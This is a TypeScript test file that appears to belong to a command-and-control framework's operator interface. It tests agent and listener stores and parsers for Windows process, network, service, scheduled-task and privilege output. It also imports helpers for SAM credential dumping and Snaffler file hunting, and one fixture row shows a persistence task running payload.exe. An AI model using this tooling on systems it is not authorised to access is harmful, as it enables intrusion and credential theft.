import { describe, it, expect, beforeEach, vi, afterEach } from "vitest";

declare const global: Record<string, unknown>;

import { useAgentStore } from "../stores/agents";
import { useListenerStore } from "../stores/listeners";
import { useJobStore } from "../stores/jobs";
import { useEventStore } from "../stores/events";
import { useActionTabStore, parseTasklist, parseNetstat, parseScQuery, parseServicesCsv, parseSchtasks, parseWhoamiPriv, parseCsvLine, parseGetChildItem, parseDriveList, extractPathFromLsOp, buildLsCommand, buildDrivesCommand, buildDownloadCommand, extractPathFromDownloadOp, buildUploadCommand, extractPathFromUploadOp, UPLOAD_OP_PREFIX, filenameFromPath, joinWindowsPath, processTabId, netstatTabId, serviceTabId, scheduledTaskTabId, privilegeTabId, fileBrowserTabId, samDumpTabId, SAM_DUMP_MARKER, generateSamTempPath, buildRegSaveCommand, buildCleanupCommand, isSamDumpDownload, isSamDumpCleanup, isSamDumpRegSave, buildSamUploadCommand, isSamDumpUpload, samDumpUploadedFilename, parseSecretsDump, parseDcc2, parseLsaSecrets, DOWNLOAD_OP_PREFIX, SNAFFLER_OP_MARKER, snafflerTabId, isSnafflerOp, buildSnafflerListCommand, buildSnafflerReadCommand, parseSnafflerFileList } from "../stores/actionTabs";
import { usePayloadsStore } from "../stores/payloads";
import { useNavigationStore } from "../stores/navigation";
import { waitForJob, resolveJob, rejectJob } from "../lib/jobWaiter";
import { idbStorage } from "../lib/idbStorage";
import { runSnafflerScan, cancelSnafflerScan } from "../lib/snafflerScan";
import type { Agent, Job, Listener, StagerInfo } from "../api/types";
import type { ProcessResult, NetstatResult, ServiceResult, ScheduledTaskResult, PrivilegeResult, SamDumpResult, SnafflerResult } from "../stores/actionTabs";

const AGENT: Agent = {
  id: "aaaa-1111",
  hostname: "DC01",
  username: "admin",
  pid: 1234,
  ip: "10.0.0.5",
  first_seen: "",
  last_seen: "",
  cwd: "",
  domain: "CORP",
  arch: "x64",
  proc: "powershell",
  sleep: 2,
  os: "windows",
};

const LISTENER: Listener = {
  id: "cccc-7777",
  name: "https-443",
  bind_host: "0.0.0.0",
  bind_port: 443,
  callback_host: "10.0.0.1",
  callback_port: 443,
  tls: true,
  alive: true,
  url: "https://0.0.0.0:443",
};

describe("AgentStore", () => {
  beforeEach(() => {
    useAgentStore.setState({ agents: [], selectedAgentId: null });
  });

  it("adds an agent", () => {
    useAgentStore.getState().addAgent(AGENT);
    expect(useAgentStore.getState().agents).toHaveLength(1);
    expect(useAgentStore.getState().agents[0].id).toBe("aaaa-1111");
  });

  it("updates existing agent on add", () => {
    useAgentStore.getState().addAgent(AGENT);
    useAgentStore.getState().addAgent({ ...AGENT, hostname: "DC02" });
    expect(useAgentStore.getState().agents).toHaveLength(1);
    expect(useAgentStore.getState().agents[0].hostname).toBe("DC02");
  });

  it("removes an agent", () => {
    useAgentStore.getState().addAgent(AGENT);
    useAgentStore.getState().removeAgent("aaaa-1111");
    expect(useAgentStore.getState().agents).toHaveLength(0);
  });

  it("clears selection when selected agent is removed", () => {
    useAgentStore.getState().addAgent(AGENT);
    useAgentStore.getState().selectAgent("aaaa-1111");
    useAgentStore.getState().removeAgent("aaaa-1111");
    expect(useAgentStore.getState().selectedAgentId).toBeNull();
  });

  it("preserves selection when other agent is removed", () => {
    useAgentStore.getState().addAgent(AGENT);
    useAgentStore.getState().addAgent({ ...AGENT, id: "bbbb-2222" });
    useAgentStore.getState().selectAgent("aaaa-1111");
    useAgentStore.getState().removeAgent("bbbb-2222");
    expect(useAgentStore.getState().selectedAgentId).toBe("aaaa-1111");
  });
});

describe("ListenerStore", () => {
  beforeEach(() => {
    useListenerStore.setState({ listeners: [] });
  });

  it("adds a listener", () => {
    useListenerStore.getState().addListener(LISTENER);
    expect(useListenerStore.getState().listeners).toHaveLength(1);
  });

  it("removes a listener", () => {
    useListenerStore.getState().addListener(LISTENER);
    useListenerStore.getState().removeListener("cccc-7777");
    expect(useListenerStore.getState().listeners).toHaveLength(0);
  });
});

describe("JobStore", () => {
  beforeEach(() => {
    useJobStore.setState({ jobs: {} });
  });

  it("sets a job", () => {
    const job: Job = {
      id: "job-1",
      op: "whoami",
      agent_id: "aaaa-1111",
      status: "completed",
      created_at: "",
      dispatched_at: null,
      completed_at: null,
      ok: true,
      result: "admin",
    };
    useJobStore.getState().setJob(job);
    expect(useJobStore.getState().jobs["job-1"].result).toBe("admin");
  });
});

describe("EventStore", () => {
  beforeEach(() => {
    useEventStore.setState({ events: [] });
  });

  it("adds events", () => {
    useEventStore.getState().addEvent("agent_new", "test message");
    expect(useEventStore.getState().events).toHaveLength(1);
    expect(useEventStore.getState().events[0].message).toBe("test message");
  });

  it("clears events", () => {
    useEventStore.getState().addEvent("agent_new", "msg1");
    useEventStore.getState().addEvent("agent_new", "msg2");
    useEventStore.getState().clearEvents();
    expect(useEventStore.getState().events).toHaveLength(0);
  });
});

// ── parseTasklist ────────────────────────────────────────────────

// Real `tasklist` (non-verbose) output from Windows
const TASKLIST_STANDARD = [
  "Image Name                     PID Session Name        Session#    Mem Usage",
  "========================= ======== ================ =========== ============",
  "System Idle Process              0 Services                   0          8 K",
  "System                           4 Services                   0        148 K",
  "svchost.exe                    816 Services                   0      8,816 K",
].join("\n");

// Real `tasklist /V` output from Windows
const TASKLIST_VERBOSE = [
  "Image Name                     PID Session Name        Session#    Mem Usage Status          User Name                                              CPU Time Window Title",
  "========================= ======== ================ =========== ============ =============== ================================================== ============ ========================================================================",
  "System Idle Process              0 Services                   0          8 K Unknown         NT AUTHORITY\\SYSTEM                                   142:40:44 N/A",
  "csrss.exe                      548 Console                    1      5,800 K Running         NT AUTHORITY\\SYSTEM                                     0:00:02 N/A",
  "MsMpEng.exe                   2960 Services                   0    198,432 K Unknown         NT AUTHORITY\\SYSTEM                                     0:05:12 N/A",
].join("\n");

describe("parseTasklist", () => {
  it("parses standard tasklist output", () => {
    const entries = parseTasklist(TASKLIST_STANDARD);
    expect(entries).toHaveLength(3);
    expect(entries[0]).toMatchObject({ name: "System Idle Process", pid: "0", sessionName: "Services" });
    expect(entries[0].user).toBe("");
    expect(entries[2].name).toBe("svchost.exe");
    expect(entries[2].pid).toBe("816");
  });

  it("parses verbose tasklist /V output with user column", () => {
    const entries = parseTasklist(TASKLIST_VERBOSE);
    expect(entries).toHaveLength(3);
    expect(entries[0]).toMatchObject({
      name: "System Idle Process",
      pid: "0",
      sessionName: "Services",
      user: "NT AUTHORITY\\SYSTEM",
    });
    expect(entries[1]).toMatchObject({
      name: "csrss.exe",
      pid: "548",
      sessionName: "Console",
      user: "NT AUTHORITY\\SYSTEM",
    });
    expect(entries[2].name).toBe("MsMpEng.exe");
    expect(entries[2].pid).toBe("2960");
  });

  it("extracts mem field correctly", () => {
    const entries = parseTasklist(TASKLIST_VERBOSE);
    expect(entries[0].mem).toBe("8 K");
    expect(entries[2].mem).toBe("198,432 K");
  });

  it("returns empty array for garbage input", () => {
    expect(parseTasklist("hello world")).toEqual([]);
    expect(parseTasklist("")).toEqual([]);
  });

  it("returns empty array when no separator line", () => {
    expect(parseTasklist("Image Name  PID\nfoo 123")).toEqual([]);
  });

  it("handles CRLF line endings", () => {
    const crlf = TASKLIST_STANDARD.replace(/\n/g, "\r\n");
    const entries = parseTasklist(crlf);
    expect(entries).toHaveLength(3);
    expect(entries[0].name).toBe("System Idle Process");
  });

  it("skips empty lines after separator", () => {
    const withBlanks = TASKLIST_STANDARD + "\n\n\n";
    const entries = parseTasklist(withBlanks);
    expect(entries).toHaveLength(3);
  });
});

// ── ActionTabStore ───────────────────────────────────────────────

function makeResult(agentId: string, label?: string): ProcessResult {
  return {
    agentId,
    agentLabel: label ?? `user@${agentId}`,
    entries: [{ name: "svchost.exe", pid: "816", sessionName: "Services", mem: "8,816 K", user: "SYSTEM" }],
    raw: "raw output",
    timestamp: new Date().toISOString(),
  };
}

describe("ActionTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", processTabs: {} });
  });

  it("starts with log tab active and no process tabs", () => {
    const state = useActionTabStore.getState();
    expect(state.activeTab).toBe("log");
    expect(Object.keys(state.processTabs)).toHaveLength(0);
  });

  it("addProcessResult creates a tab and switches to it", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(state.processTabs["agent-1"]).toBeDefined();
    expect(state.activeTab).toBe(processTabId("agent-1"));
  });

  it("addProcessResult for two agents creates two tabs", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    useActionTabStore.getState().addProcessResult(makeResult("agent-2"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.processTabs)).toHaveLength(2);
    expect(state.activeTab).toBe(processTabId("agent-2"));
  });

  it("addProcessResult for same agent replaces old result", () => {
    const r1 = makeResult("agent-1");
    r1.raw = "first";
    useActionTabStore.getState().addProcessResult(r1);

    const r2 = makeResult("agent-1");
    r2.raw = "second";
    useActionTabStore.getState().addProcessResult(r2);

    const state = useActionTabStore.getState();
    expect(Object.keys(state.processTabs)).toHaveLength(1);
    expect(state.processTabs["agent-1"].raw).toBe("second");
  });

  it("removeProcessTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    expect(useActionTabStore.getState().activeTab).toBe(processTabId("agent-1"));

    useActionTabStore.getState().removeProcessTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.processTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removeProcessTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    useActionTabStore.getState().addProcessResult(makeResult("agent-2"));
    // active is now agent-2
    useActionTabStore.getState().removeProcessTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(processTabId("agent-2"));
  });

  it("clearProcessTabs removes all and resets to log", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    useActionTabStore.getState().addProcessResult(makeResult("agent-2"));
    useActionTabStore.getState().clearProcessTabs();
    const state = useActionTabStore.getState();
    expect(Object.keys(state.processTabs)).toHaveLength(0);
    expect(state.activeTab).toBe("log");
  });

  it("setActiveTab switches tab", () => {
    useActionTabStore.getState().setActiveTab("proc:agent-1");
    expect(useActionTabStore.getState().activeTab).toBe("proc:agent-1");
    useActionTabStore.getState().setActiveTab("log");
    expect(useActionTabStore.getState().activeTab).toBe("log");
  });
});

// ── parseNetstat ─────────────────────────────────────────────────

const NETSTAT_STANDARD = [
  "",
  "Active Connections",
  "",
  "  Proto  Local Address          Foreign Address        State           PID",
  "  TCP    0.0.0.0:135            0.0.0.0:0              LISTENING       664",
  "  TCP    10.0.0.5:49742         52.182.143.211:443     ESTABLISHED     2048",
  "  TCP    192.168.1.5:445        192.168.1.10:50123     ESTABLISHED     4",
  "  UDP    0.0.0.0:500            *:*                                    1234",
  "  UDP    0.0.0.0:4500           *:*                                    1234",
].join("\n");

describe("parseNetstat", () => {
  it("parses standard netstat -ano output", () => {
    const entries = parseNetstat(NETSTAT_STANDARD);
    expect(entries).toHaveLength(5);
    expect(entries[0]).toMatchObject({
      proto: "TCP",
      localAddress: "0.0.0.0:135",
      foreignAddress: "0.0.0.0:0",
      state: "LISTENING",
      pid: "664",
    });
    expect(entries[1]).toMatchObject({
      proto: "TCP",
      localAddress: "10.0.0.5:49742",
      foreignAddress: "52.182.143.211:443",
      state: "ESTABLISHED",
      pid: "2048",
    });
  });

  it("parses UDP lines with no state (4 tokens)", () => {
    const entries = parseNetstat(NETSTAT_STANDARD);
    const udp = entries.filter((e) => e.proto === "UDP");
    expect(udp).toHaveLength(2);
    expect(udp[0]).toMatchObject({
      proto: "UDP",
      localAddress: "0.0.0.0:500",
      foreignAddress: "*:*",
      state: "",
      pid: "1234",
    });
  });

  it("handles CRLF line endings", () => {
    const crlf = NETSTAT_STANDARD.replace(/\n/g, "\r\n");
    const entries = parseNetstat(crlf);
    expect(entries).toHaveLength(5);
    expect(entries[0].proto).toBe("TCP");
  });

  it("returns empty array for empty input", () => {
    expect(parseNetstat("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseNetstat("hello world\nfoo bar")).toEqual([]);
  });

  it("returns empty array when no header line", () => {
    expect(parseNetstat("Active Connections\n\n  TCP 0.0.0.0:80 0.0.0.0:0 LISTENING 4")).toEqual([]);
  });
});

// ── NetstatTabStore ──────────────────────────────────────────────

function makeNetstatResult(agentId: string, label?: string): NetstatResult {
  return {
    agentId,
    agentLabel: label ?? `user@${agentId}`,
    entries: [
      { proto: "TCP", localAddress: "0.0.0.0:135", foreignAddress: "0.0.0.0:0", state: "LISTENING", pid: "664" },
    ],
    raw: "raw netstat output",
    timestamp: new Date().toISOString(),
  };
}

describe("NetstatTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", processTabs: {}, netstatTabs: {} });
  });

  it("addNetstatResult creates a tab and switches to it", () => {
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(state.netstatTabs["agent-1"]).toBeDefined();
    expect(state.activeTab).toBe(netstatTabId("agent-1"));
  });

  it("addNetstatResult for two agents creates two tabs", () => {
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-2"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.netstatTabs)).toHaveLength(2);
    expect(state.activeTab).toBe(netstatTabId("agent-2"));
  });

  it("addNetstatResult for same agent replaces old result", () => {
    const r1 = makeNetstatResult("agent-1");
    r1.raw = "first";
    useActionTabStore.getState().addNetstatResult(r1);

    const r2 = makeNetstatResult("agent-1");
    r2.raw = "second";
    useActionTabStore.getState().addNetstatResult(r2);

    const state = useActionTabStore.getState();
    expect(Object.keys(state.netstatTabs)).toHaveLength(1);
    expect(state.netstatTabs["agent-1"].raw).toBe("second");
  });

  it("removeNetstatTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    expect(useActionTabStore.getState().activeTab).toBe(netstatTabId("agent-1"));

    useActionTabStore.getState().removeNetstatTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.netstatTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removeNetstatTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-2"));
    // active is now agent-2
    useActionTabStore.getState().removeNetstatTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(netstatTabId("agent-2"));
  });

  it("netstat and process tabs coexist independently", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.processTabs)).toHaveLength(1);
    expect(Object.keys(state.netstatTabs)).toHaveLength(1);
    expect(state.activeTab).toBe(netstatTabId("agent-1"));
  });
});

// ── parseScQuery ─────────────────────────────────────────────────

const SC_QUERY_OUTPUT = [
  "",
  "SERVICE_NAME: wuauserv",
  "DISPLAY_NAME: Windows Update",
  "        TYPE               : 20  WIN32_SHARE_PROCESS",
  "        STATE              : 1  STOPPED",
  "        WIN32_EXIT_CODE    : 0  (0x0)",
  "        SERVICE_EXIT_CODE  : 0  (0x0)",
  "        CHECKPOINT         : 0x0",
  "        WAIT_HINT          : 0x0",
  "",
  "SERVICE_NAME: WinDefend",
  "DISPLAY_NAME: Microsoft Defender Antivirus Service",
  "        TYPE               : 10  WIN32_OWN_PROCESS",
  "        STATE              : 4  RUNNING",
  "        PID                : 2960",
  "        WIN32_EXIT_CODE    : 0  (0x0)",
  "        SERVICE_EXIT_CODE  : 0  (0x0)",
  "        CHECKPOINT         : 0x0",
  "        WAIT_HINT          : 0x0",
  "",
  "SERVICE_NAME: Spooler",
  "DISPLAY_NAME: Print Spooler",
  "        TYPE               : 110  WIN32_OWN_PROCESS  (interactive)",
  "        STATE              : 4  RUNNING",
  "        PID                : 1844",
  "        WIN32_EXIT_CODE    : 0  (0x0)",
  "        SERVICE_EXIT_CODE  : 0  (0x0)",
  "        CHECKPOINT         : 0x0",
  "        WAIT_HINT          : 0x0",
].join("\n");

describe("parseScQuery", () => {
  it("parses standard sc query output", () => {
    const entries = parseScQuery(SC_QUERY_OUTPUT);
    expect(entries).toHaveLength(3);
    expect(entries[0]).toMatchObject({
      name: "wuauserv",
      displayName: "Windows Update",
      state: "STOPPED",
      pid: "",
      pathName: "",
    });
    expect(entries[1]).toMatchObject({
      name: "WinDefend",
      displayName: "Microsoft Defender Antivirus Service",
      state: "RUNNING",
      pid: "2960",
      pathName: "",
    });
    expect(entries[2]).toMatchObject({
      name: "Spooler",
      displayName: "Print Spooler",
      state: "RUNNING",
      pid: "1844",
      pathName: "",
    });
  });

  it("handles CRLF line endings", () => {
    const crlf = SC_QUERY_OUTPUT.replace(/\n/g, "\r\n");
    const entries = parseScQuery(crlf);
    expect(entries).toHaveLength(3);
    expect(entries[0].name).toBe("wuauserv");
  });

  it("returns empty array for empty input", () => {
    expect(parseScQuery("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseScQuery("hello world\nfoo bar")).toEqual([]);
  });

  it("parses single service block", () => {
    const single = [
      "SERVICE_NAME: bits",
      "DISPLAY_NAME: Background Intelligent Transfer Service",
      "        STATE              : 1  STOPPED",
    ].join("\n");
    const entries = parseScQuery(single);
    expect(entries).toHaveLength(1);
    expect(entries[0]).toMatchObject({ name: "bits", state: "STOPPED", pid: "", pathName: "" });
  });
});

// ── ServiceTabStore ──────────────────────────────────────────────

function makeServiceResult(agentId: string, label?: string): ServiceResult {
  return {
    agentId,
    agentLabel: label ?? `user@${agentId}`,
    entries: [
      { name: "wuauserv", displayName: "Windows Update", state: "RUNNING", pid: "1234", pathName: "C:\\Windows\\system32\\svchost.exe" },
    ],
    raw: "raw sc query output",
    timestamp: new Date().toISOString(),
  };
}

describe("ServiceTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", processTabs: {}, netstatTabs: {}, serviceTabs: {} });
  });

  it("addServiceResult creates a tab and switches to it", () => {
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(state.serviceTabs["agent-1"]).toBeDefined();
    expect(state.activeTab).toBe(serviceTabId("agent-1"));
  });

  it("addServiceResult for two agents creates two tabs", () => {
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-1"));
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-2"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.serviceTabs)).toHaveLength(2);
    expect(state.activeTab).toBe(serviceTabId("agent-2"));
  });

  it("addServiceResult for same agent replaces old result", () => {
    const r1 = makeServiceResult("agent-1");
    r1.raw = "first";
    useActionTabStore.getState().addServiceResult(r1);

    const r2 = makeServiceResult("agent-1");
    r2.raw = "second";
    useActionTabStore.getState().addServiceResult(r2);

    const state = useActionTabStore.getState();
    expect(Object.keys(state.serviceTabs)).toHaveLength(1);
    expect(state.serviceTabs["agent-1"].raw).toBe("second");
  });

  it("removeServiceTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-1"));
    expect(useActionTabStore.getState().activeTab).toBe(serviceTabId("agent-1"));

    useActionTabStore.getState().removeServiceTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.serviceTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removeServiceTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-1"));
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-2"));
    useActionTabStore.getState().removeServiceTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(serviceTabId("agent-2"));
  });

  it("all four tab types coexist independently", () => {
    useActionTabStore.getState().addProcessResult(makeResult("agent-1"));
    useActionTabStore.getState().addNetstatResult(makeNetstatResult("agent-1"));
    useActionTabStore.getState().addServiceResult(makeServiceResult("agent-1"));
    useActionTabStore.getState().addScheduledTaskResult(makeSchtaskResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(Object.keys(state.processTabs)).toHaveLength(1);
    expect(Object.keys(state.netstatTabs)).toHaveLength(1);
    expect(Object.keys(state.serviceTabs)).toHaveLength(1);
    expect(Object.keys(state.scheduledTaskTabs)).toHaveLength(1);
    expect(state.activeTab).toBe(scheduledTaskTabId("agent-1"));
  });
});

// ── parseCsvLine ─────────────────────────────────────────────────

describe("parseCsvLine", () => {
  it("parses simple quoted fields", () => {
    expect(parseCsvLine('"a","b","c"')).toEqual(["a", "b", "c"]);
  });

  it("handles escaped quotes", () => {
    expect(parseCsvLine('"say ""hello""","b"')).toEqual(['say "hello"', "b"]);
  });

  it("handles unquoted fields", () => {
    expect(parseCsvLine("a,b,c")).toEqual(["a", "b", "c"]);
  });

  it("handles empty fields", () => {
    expect(parseCsvLine('"","",""')).toEqual(["", "", ""]);
  });

  it("handles commas inside quoted fields", () => {
    expect(parseCsvLine('"a,b","c"')).toEqual(["a,b", "c"]);
  });
});

// ── parseServicesCsv ─────────────────────────────────────────────

const SERVICES_CSV = [
  '"Name","DisplayName","State","PathName","ProcessId"',
  '"wuauserv","Windows Update","Stopped","C:\\Windows\\system32\\svchost.exe -k netsvcinst","0"',
  '"WinDefend","Microsoft Defender Antivirus Service","Running","""C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe""","2960"',
  '"Spooler","Print Spooler","Running","C:\\Windows\\System32\\spoolsv.exe","1844"',
].join("\n");

describe("parseServicesCsv", () => {
  it("parses CSV services output with PathName", () => {
    const entries = parseServicesCsv(SERVICES_CSV);
    expect(entries).toHaveLength(3);
    expect(entries[0]).toMatchObject({
      name: "wuauserv",
      displayName: "Windows Update",
      state: "Stopped",
      pathName: "C:\\Windows\\system32\\svchost.exe -k netsvcinst",
      pid: "0",
    });
    expect(entries[1].pathName).toBe('"C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\MsMpEng.exe"');
    expect(entries[2]).toMatchObject({
      name: "Spooler",
      state: "Running",
      pathName: "C:\\Windows\\System32\\spoolsv.exe",
      pid: "1844",
    });
  });

  it("returns empty array for empty input", () => {
    expect(parseServicesCsv("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseServicesCsv("hello world")).toEqual([]);
  });

  it("handles CRLF line endings", () => {
    const crlf = SERVICES_CSV.replace(/\n/g, "\r\n");
    const entries = parseServicesCsv(crlf);
    expect(entries).toHaveLength(3);
  });
});

// ── parseSchtasks ────────────────────────────────────────────────

const SCHTASKS_CSV = [
  '"HostName","TaskName","Next Run Time","Status","Logon Mode","Last Run Time","Last Result","Author","Task To Run","Start In","Comment","Scheduled Task State","Idle Time","Power Management","Run As User","Delete Task If Not Rescheduled","Stop Task If Runs X Hours and X Mins","Schedule","Schedule Type","Start Time","Start Date","End Date","Days","Months","Repeat: Every","Repeat: Until: Time","Repeat: Until: Duration","Repeat: Stop If Still Running"',
  '"DC01","\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan","N/A","Ready","Interactive/Background","2/28/2026 3:00:00 AM","0","Microsoft Corporation","C:\\Windows\\system32\\usoclient.exe StartScan","N/A","N/A","Enabled","Disabled","Stop On Battery Mode, No Start On Batteries","SYSTEM","Disabled","72:00:00","Scheduling data is not available in this format.","Scheduling data is not available in this format.","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A"',
  '"DC01","\\Persistence\\EvilTask","11:00:00 PM","Ready","Interactive Only","2/27/2026 11:00:00 PM","0","admin","C:\\Users\\Public\\payload.exe","N/A","N/A","Enabled","Disabled","","SYSTEM","Disabled","72:00:00","At 11:00 PM every day","Daily","11:00:00 PM","1/1/2026","N/A","Every 1 day(s)","N/A","N/A","N/A","N/A","N/A"',
].join("\n");

describe("parseSchtasks", () => {
  it("parses schtasks CSV output", () => {
    const entries = parseSchtasks(SCHTASKS_CSV);
    expect(entries).toHaveLength(2);
    expect(entries[0]).toMatchObject({
      taskName: "\\Microsoft\\Windows\\UpdateOrchestrator\\Schedule Scan",
      status: "Ready",
      nextRun: "N/A",
      command: "C:\\Windows\\system32\\usoclient.exe StartScan",
      runAsUser: "SYSTEM",
    });
    expect(entries[1]).toMatchObject({
      taskName: "\\Persistence\\EvilTask",
      status: "Ready",
      command: "C:\\Users\\Public\\payload.exe",
      runAsUser: "SYSTEM",
    });
  });

  it("returns empty array for empty input", () => {
    expect(parseSchtasks("")).toEqual([]);
  });

  it("returns empty array for garbage input", () => {
    expect(parseSchtasks("hello world")).toEqual([]);
  });

  it("handles CRLF line endings", () => {
    const crlf = SCHTASKS_CSV.replace(/\n/g, "\r\n");
    const entries = parseSchtasks(crlf);
    expect(entries).toHaveLength(2);
  });

  it("deduplicates tasks with multiple triggers", () => {
    const header = '"HostName","TaskName","Next Run Time","Status","Logon Mode","Last Run Time","Last Result","Author","Task To Run","Start In","Comment","Scheduled Task State","Idle Time","Power Management","Run As User","Delete Task If Not Rescheduled","Stop Task If Runs X Hours and X Mins","Schedule","Schedule Type","Start Time","Start Date","End Date","Days","Months","Repeat: Every","Repeat: Until: Time","Repeat: Until: Duration","Repeat: Stop If Still Running"';
    const row = '"DC01","\\Folder\\Task1","N/A","Ready","Interactive/Background","N/A","0","","cmd.exe","N/A","N/A","Enabled","Disabled","","SYSTEM","Disabled","72:00:00","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A"';
    const csv = [header, row, row, row].join("\n");
    const entries = parseSchtasks(csv);
    expect(entries).toHaveLength(1);
    expect(entries[0].taskName).toBe("\\Folder\\Task1");
  });

  it("skips repeated header rows from multiple folders", () => {
    const header = '"HostName","TaskName","Next Run Time","Status","Logon Mode","Last Run Time","Last Result","Author","Task To Run","Start In","Comment","Scheduled Task State","Idle Time","Power Management","Run As User","Delete Task If Not Rescheduled","Stop Task If Runs X Hours and X Mins","Schedule","Schedule Type","Start Time","Start Date","End Date","Days","Months","Repeat: Every","Repeat: Until: Time","Repeat: Until: Duration","Repeat: Stop If Still Running"';
    const row1 = '"DC01","\\Folder1\\Task1","N/A","Ready","Interactive/Background","N/A","0","","cmd.exe","N/A","N/A","Enabled","Disabled","","SYSTEM","Disabled","72:00:00","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A"';
    const row2 = '"DC01","\\Folder2\\Task2","N/A","Disabled","Interactive/Background","N/A","0","","notepad.exe","N/A","N/A","Enabled","Disabled","","SYSTEM","Disabled","72:00:00","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A","N/A"';
    const csv = [header, row1, header, row2].join("\n");
    const entries = parseSchtasks(csv);
    expect(entries).toHaveLength(2);
    expect(entries[0].taskName).toBe("\\Folder1\\Task1");
    expect(entries[1].taskName).toBe("\\Folder2\\Task2");
  });
});

// ── ScheduledTaskTabStore ────────────────────────────────────────

function makeSchtaskResult(agentId: string, label?: string): ScheduledTaskResult {
  return {
    agentId,
    agentLabel: label ?? `user@${agentId}`,
    entries: [
      { taskName: "\\Test\\Task", status: "Ready", nextRun: "N/A", command: "cmd.exe", runAsUser: "SYSTEM" },
    ],
    raw: "raw schtasks output",
    timestamp: new Date().toISOString(),
  };
}

describe("ScheduledTaskTabStore", () => {
  beforeEach(() => {
    useActionTabStore.setState({ activeTab: "log", processTabs: {}, netstatTabs: {}, serviceTabs: {}, scheduledTaskTabs: {} });
  });

  it("addScheduledTaskResult creates a tab and switches to it", () => {
    useActionTabStore.getState().addScheduledTaskResult(makeSchtaskResult("agent-1"));
    const state = useActionTabStore.getState();
    expect(state.scheduledTaskTabs["agent-1"]).toBeDefined();
    expect(state.activeTab).toBe(scheduledTaskTabId("agent-1"));
  });

  it("addScheduledTaskResult for same agent replaces old result", () => {
    const r1 = makeSchtaskResult("agent-1");
    r1.raw = "first";
    useActionTabStore.getState().addScheduledTaskResult(r1);

    const r2 = makeSchtaskResult("agent-1");
    r2.raw = "second";
    useActionTabStore.getState().addScheduledTaskResult(r2);

    const state = useActionTabStore.getState();
    expect(Object.keys(state.scheduledTaskTabs)).toHaveLength(1);
    expect(state.scheduledTaskTabs["agent-1"].raw).toBe("second");
  });

  it("removeScheduledTaskTab removes tab and switches to log if active", () => {
    useActionTabStore.getState().addScheduledTaskResult(makeSchtaskResult("agent-1"));
    useActionTabStore.getState().removeScheduledTaskTab("agent-1");
    const state = useActionTabStore.getState();
    expect(state.scheduledTaskTabs["agent-1"]).toBeUndefined();
    expect(state.activeTab).toBe("log");
  });

  it("removeScheduledTaskTab preserves activeTab if closing a different tab", () => {
    useActionTabStore.getState().addScheduledTaskResult(makeSchtaskResult("agent-1"));
    useActionTabStore.getState().addScheduledTaskResult(makeSchtaskResult("agent-2"));
    useActionTabStore.getState().removeScheduledTaskTab("agent-1");
    expect(useActionTabStore.getState().activeTab).toBe(scheduledTaskTabId("agent-2"));
  });
});

// ── parseWhoamiPriv ─────────────────────────────────────────────

const WHOAMI_PRIV = [
  "",
  "PRIVILEGES INFORMATION",
  "----------------------",
  "",
  "Privilege Name                            Description                                                        State   ",
  "========================================= ================================================================== ========",
  "SeDebugPrivilege                          Debug programs                                                     Enabled ",
  "SeChangeNotifyPrivilege                   Bypass traverse checking                                           Enabled ",
  "SeImpersonatePrivilege                    Impersonate a client after authentication                          Enabled ",
  "SeShutdownPrivilege                       Shut down the system                                               Disabled",
  "SeUndockPrivilege                         Remove computer from docking station                               Disabled",
].join("\n");

describe("parseWhoamiPriv", () => {
  it("parses typical whoami /priv output", () => {
